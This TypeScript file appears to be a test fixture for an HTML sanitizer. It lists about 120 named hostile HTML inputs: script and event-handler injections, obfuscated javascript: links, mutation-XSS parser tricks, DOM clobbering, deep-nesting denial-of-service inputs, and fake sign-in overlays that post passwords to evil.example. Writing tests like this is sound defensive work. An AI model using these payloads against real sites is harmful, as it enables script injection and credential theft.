export interface Attack {
  readonly name: string;
  readonly html: string;
}

export function mulberry(seed: number): () => number {
  let state = seed >>> 0;
  return () => {
    state = (state + 0x6d2b79f5) >>> 0;
    let mixed = state;
    mixed = Math.imul(mixed ^ (mixed >>> 15), mixed | 1);
    mixed ^= mixed + Math.imul(mixed ^ (mixed >>> 7), mixed | 61);
    return ((mixed ^ (mixed >>> 14)) >>> 0) / 4294967296;
  };
}

const EVIL = "https://evil.example";

const named: readonly (readonly [name: string, html: string])[] = [
  ["a script", "<p>before</p><script>ran('a script')</script><p>after</p>"],
  ["a script from another site", `<script src="${EVIL}/a.js"></script>`],
  ["a script of a module", `<script type="module">import "${EVIL}/m.js"; ran('module')</script>`],
  ["a script in upper case", "<SCRIPT>ran('upper')</SCRIPT>"],
  ["a script with a broken end", "<script>ran('broken end')</script foo=\">\"><p>x</p>"],
  ["a handler on an image", `<img src="x" onerror="ran('onerror')">`],
  ["a handler on a loaded image", `<img src="/src/frame/icon.svg" onload="ran('onload')">`],
  [
    "a handler on a paragraph",
    `<p onclick="ran('onclick')" onmouseover="ran('over')" onfocus="ran('focus')" tabindex="0" autofocus>hover</p>`,
  ],
  [
    "a handler on details",
    `<details open ontoggle="ran('toggle')"><summary>s</summary>d</details>`,
  ],
  ["a handler on a body", `<body onload="ran('body')" onpageshow="ran('pageshow')">b</body>`],
  [
    "a handler on an animation",
    `<style>@keyframes x{}</style><p style="animation-name:x" onanimationstart="ran('animation')">a</p>`,
  ],
  ["a handler on a marquee", `<marquee onstart="ran('marquee')">m</marquee>`],
  [
    "a handler on a video",
    `<video autoplay onloadstart="ran('video')" src="${EVIL}/v.mp4"><source onerror="ran('source')" src="x"></video>`,
  ],
  ["a handler on an audio", `<audio src="x" onerror="ran('audio')"></audio>`],
  ["a handler with an unusual separator", `<img/src="x"/onerror="ran('slash')">`],
  ["a handler without quotes", "<img src=x onerror=ran('bare')>"],
  [
    "a handler in an attribute with a newline",
    `<img src=x on\nerror="ran('newline')" onerror\n=\n"ran('spaced')">`,
  ],
  ["a link with javascript", `<a href="javascript:ran('href')">click</a>`],
  ["a link with javascript in mixed case", `<a href="JaVaScRiPt:ran('case')">click</a>`],
  ["a link with javascript and a tab", `<a href="jav&#x09;ascript:ran('tab')">click</a>`],
  ["a link with javascript and a newline", `<a href="java\nscript:ran('newline href')">click</a>`],
  [
    "a link with javascript and a leading control",
    `<a href="&#1;javascript:ran('control')">click</a>`,
  ],
  [
    "a link with javascript in references",
    `<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;ran('refs')">click</a>`,
  ],
  ["a link with data", `<a href="data:text/html,<script>ran('data href')</script>">click</a>`],
  ["a link with vbscript", `<a href="vbscript:ran('vb')">click</a>`],
  [
    "a link with a target and an opener",
    `<a href="${EVIL}/opener" target="_top" rel="opener">click</a>`,
  ],
  ["a link with a ping", `<a href="https://example.org/" ping="${EVIL}/ping">click</a>`],
  [
    "an area with javascript",
    `<map name="m"><area shape="rect" coords="0,0,9999,9999" href="javascript:ran('area')"></map><img usemap="#m" src="x">`,
  ],
  ["a frame", `<iframe src="${EVIL}/frame"></iframe>`],
  ["a frame with a document", `<iframe srcdoc="<script>parent.ran('srcdoc')</script>"></iframe>`],
  ["a frame with javascript", `<iframe src="javascript:parent.ran('frame js')"></iframe>`],
  ["a frameset", `<frameset><frame src="${EVIL}/frameset"></frameset>`],
  ["an object", `<object data="${EVIL}/object" type="text/html"></object>`],
  [
    "an object with data",
    `<object data="data:text/html,<script>parent.ran('object')</script>"></object>`,
  ],
  ["an embed", `<embed src="${EVIL}/embed" type="text/html">`],
  ["an applet", `<applet code="x" codebase="${EVIL}/"></applet>`],
  [
    "svg with a script",
    `<svg xmlns="http://www.w3.org/2000/svg"><script>ran('svg script')</script></svg>`,
  ],
  ["svg with a handler", `<svg onload="ran('svg onload')"><circle r="10"/></svg>`],
  [
    "svg with an animation",
    `<svg><animate onbegin="ran('animate')" attributeName="x" dur="1s"/><set attributeName="href" to="javascript:ran('set')"/></svg>`,
  ],
  [
    "svg with a link",
    `<svg><a xlink:href="javascript:ran('xlink')"><text y="20">click</text></a></svg>`,
  ],
  [
    "svg with a foreign object",
    `<svg><foreignObject><body onload="ran('foreign')"><img src=x onerror="ran('foreign img')"></body></foreignObject></svg>`,
  ],
  ["svg with use", `<svg><use href="${EVIL}/sprite.svg#x"/></svg>`],
  ["svg with an image", `<svg><image href="${EVIL}/svg-image.png"/></svg>`],
  [
    "math with a handler",
    `<math><mi xlink:href="javascript:ran('math')" onclick="ran('math click')">x</mi></math>`,
  ],
  [
    "math with an action",
    `<math><maction actiontype="statusline#${EVIL}/math" xlink:href="javascript:ran('maction')">x</maction></math>`,
  ],
  [
    "a form",
    `<form action="${EVIL}/form" method="post"><input name="password" type="password"><button>Sign in</button></form>`,
  ],
  [
    "a form with an action on its button",
    `<form><button formaction="javascript:ran('formaction')">go</button><input type="image" src="${EVIL}/input.png"></form>`,
  ],
  ["an input that takes the focus", `<input autofocus onfocus="ran('autofocus')">`],
  [
    "a field that names a form of the page",
    `<input form="x" name="y"><button form="x" formaction="${EVIL}/steal">b</button>`,
  ],
  [
    "a style element",
    `<style>body { display: none } #root { visibility: hidden }</style><p>styled</p>`,
  ],
  ["a style element with an import", `<style>@import url("${EVIL}/import.css");</style>`],
  [
    "a style attribute",
    `<p style="position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:99999;background:red">cover</p>`,
  ],
  ["a style attribute with an address", `<p style="background:url(${EVIL}/background.png)">b</p>`],
  ["a style attribute with an expression", `<p style="width:expression(ran('expression'))">e</p>`],
  ["a link to a style sheet", `<link rel="stylesheet" href="${EVIL}/sheet.css">`],
  [
    "a link that fetches ahead",
    `<link rel="prefetch" href="${EVIL}/prefetch"><link rel="dns-prefetch" href="${EVIL}"><link rel="preload" as="image" href="${EVIL}/preload.png">`,
  ],
  ["a base", `<base href="${EVIL}/" target="_top"><a href="/relative">relative</a>`],
  ["a meta that reloads", `<meta http-equiv="refresh" content="0;url=${EVIL}/refresh">`],
  [
    "a meta with a policy",
    `<meta http-equiv="Content-Security-Policy" content="script-src 'unsafe-inline'"><script>ran('meta csp')</script>`,
  ],
  ["a meta with a cookie", `<meta http-equiv="Set-Cookie" content="a=b">`],
  [
    "a template",
    `<template><script>ran('template')</script><img src=x onerror="ran('template img')"></template>`,
  ],
  [
    "a template with a shadow root",
    `<div><template shadowrootmode="open"><script>ran('shadow')</script><style>:host{position:fixed;inset:0}</style></template></div>`,
  ],
  [
    "a noscript that ends early",
    `<noscript><p title="</noscript><img src=x onerror=ran('noscript')>"></noscript>`,
  ],
  [
    "a title that ends early",
    `<title><p title="</title><img src=x onerror=ran('title')>"></title>`,
  ],
  [
    "a textarea that ends early",
    `<textarea><p title="</textarea><img src=x onerror=ran('textarea')>"></textarea>`,
  ],
  [
    "a style that ends early",
    `<style><p title="</style><img src=x onerror=ran('style')>"></style>`,
  ],
  ["an xmp that ends early", `<xmp><p title="</xmp><img src=x onerror=ran('xmp')>"></xmp>`],
  ["a comment that ends early", `<!--<p title="--><img src=x onerror=ran('comment')>">-->`],
  ["a comment that ends in a bang", `<!--a--!><img src=x onerror=ran('bang')>-->`],
  ["an attribute that holds a tag", `<p title="<img src=x onerror=ran('in attribute')>">t</p>`],
  [
    "a listing in math",
    `<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;/mglyph&gt;&lt;img src=1 onerror=ran('mglyph')&gt;">`,
  ],
  ["a style in svg", `<svg></p><style><a id="</style><img src=1 onerror=ran('svg style')>">`],
  [
    "a form in a form",
    `<form><math><mtext></form><form><mglyph><style></math><img src onerror=ran('form math')>`,
  ],
  [
    "a table that moves its text",
    `<table><tr><td><svg><desc><table><caption><img src=x onerror=ran('foster')></caption></table></desc></svg></td></tr></table>`,
  ],
  ["a select with a script", `<select><option><script>ran('select')</script></option></select>`],
  ["a plaintext", `<plaintext><img src=x onerror=ran('plaintext')>`],
  ["a cdata section", `<![CDATA[<img src=x onerror=ran('cdata')>]]>`],
  ["an instruction", `<?xml-stylesheet href="${EVIL}/x.xsl"?><?php ran('php') ?>`],
  [
    "a clobbered name of the page",
    `<img name="body"><img name="cookie"><form name="getElementById"></form><a id="root">r</a><a id="ran" href="x:y">r</a>`,
  ],
  [
    "a clobbered property",
    `<form id="location"><input name="href"></form><img name="currentScript"><a id="defaultView"></a>`,
  ],
  [
    "a clobbered form",
    `<form id="f"><input name="attributes"><input name="parentNode"><input name="nodeName"><input name="innerHTML"></form>`,
  ],
  [
    "an element that covers the page",
    `<div style="position:fixed;inset:0;background:#fff;z-index:2147483647"><h1>Sign in again</h1><form action="${EVIL}/phish"><input type="password"></form></div>`,
  ],
  [
    "a dialog that covers the page",
    `<dialog open style="position:fixed;inset:0">Your session ended</dialog>`,
  ],
  ["a popover", `<div popover id="p">pop</div><button popovertarget="p" autofocus>open</button>`],
  ["an image that is very large", `<img src="/src/frame/icon.svg" width="100000" height="100000">`],
  [
    "a table that is very wide",
    `<table width="100000"><tr><td width="100000" nowrap>${"wide ".repeat(50)}</td></tr></table>`,
  ],
  ["a word that does not break", `<p>${"W".repeat(20_000)}</p>`],
  ["an image of another site", `<img src="${EVIL}/pixel.gif" alt="pixel">`],
  [
    "an image with a set",
    `<img srcset="${EVIL}/set-1x.png 1x, ${EVIL}/set-2x.png 2x" sizes="100vw">`,
  ],
  [
    "a picture",
    `<picture><source srcset="${EVIL}/picture.webp" type="image/webp"><img src="${EVIL}/picture.png"></picture>`,
  ],
  ["an image without a scheme", `<img src="//evil.example/scheme.gif">`],
  [
    "an image with data",
    `<img src="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg' onload='ran(&quot;data svg&quot;)'/>">`,
  ],
  [
    "an image that names a path as its attachment",
    `<img data-attachment="../../../v1/libraries" src="${EVIL}/attachment.png">`,
  ],
  [
    "an image input and a background",
    `<input type="image" src="${EVIL}/input.png"><table background="${EVIL}/table.png"><tr><td background="${EVIL}/td.png">t</td></tr></table><body background="${EVIL}/body.png">`,
  ],
  ["a video with a poster", `<video poster="${EVIL}/poster.png" controls></video>`],
  [
    "a sound",
    `<audio autoplay src="${EVIL}/sound.mp3"></audio><bgsound src="${EVIL}/bgsound.mid">`,
  ],
  ["a track", `<video><track default src="${EVIL}/track.vtt"></video>`],
  [
    "a custom element",
    `<x-note onclick="ran('custom')"><xotero-app is="x-button">custom</xotero-app></x-note>`,
  ],
  [
    "a customized built-in",
    `<p is="x-paragraph" onclick="ran('is')">p</p><button is="x-button">b</button>`,
  ],
  ["a slot and a part", `<slot name="x"></slot><p part="x" exportparts="x" slot="x">s</p>`],
  ["a link that downloads", `<a href="${EVIL}/file.exe" download="invoice.pdf">invoice</a>`],
  ["an address with a turned name", `<a href="https://example.org/\u202egnp.exe">file</a>`],
  [
    "an address that is relative",
    `<a href="/v1/session" target="_self">here</a><a href="?x=1">there</a><a href="#root">root</a>`,
  ],
  ["paragraphs in paragraphs", "<p>a<p>b<p>c</p></p></p>"],
  ["inline elements that cross", "<b><i>a</b>b</i><u><s>c</u>d</s>"],
  ["a list without ends", "<ul><li>a<li>b<ol><li>c<li>d</ul>e</ol>"],
  ["a table without ends", "<table><tr><td>a<td>b<tr><td>c<table><tr><td>d</table>e"],
  ["ends without starts", "</p></div></table></td></b></script></svg>text"],
  ["a tag that never ends", `<p>a</p><img src="x" onerror="ran('eof')"`],
  ["an attribute that never ends", `<p>a</p><p title="x`],
  [
    "null characters",
    `<scr\u0000ipt>ran('nul')</scr\u0000ipt><img src=x o\u0000nerror="ran('nul attr')">`,
  ],
  ["a tag after a less-than sign", `<<script>ran('double')</script>`],
  ["a script split by a comment", `<scr<!-- -->ipt>ran('split')</scr<!-- -->ipt>`],
  ["a script that a filter would join", `<scr<script>ipt>ran('joined')</scr</script>ipt>`],
  ["references to a script", `&lt;script&gt;ran('refs text')&lt;/script&gt;`],
  ["references twice", `&amp;lt;img src=x onerror=ran('twice')&amp;gt;`],
  ["many levels", "<div>".repeat(20_000) + "deep" + "</div>".repeat(20_000)],
  ["many inline levels", "<b><i><u>".repeat(20_000) + "deep"],
  ["many lists", "<ul><li>".repeat(5_000) + "deep"],
  ["many tables", "<table><tr><td>".repeat(3_000) + "deep"],
  ["many quotes", "<blockquote>".repeat(10_000) + "deep"],
  ["an end tag with the name of a property of every object", "<p>one</p></constructor><p>two</p>"],
  ["a start tag with the name of a property of every object", "<p>one</p><constructor>two"],
  ["comments that end with --!> before one far -->", `${"<!--a--!>".repeat(44_000)}-->`],
];

export const attacks: readonly Attack[] = named.map(([name, html]) => ({ name, html }));

export function nested(bytes: number): string {
  const open = "<div><b><i><span><blockquote><ul><li>";
  return `${open.repeat(Math.ceil(bytes / open.length))}the end`;
}
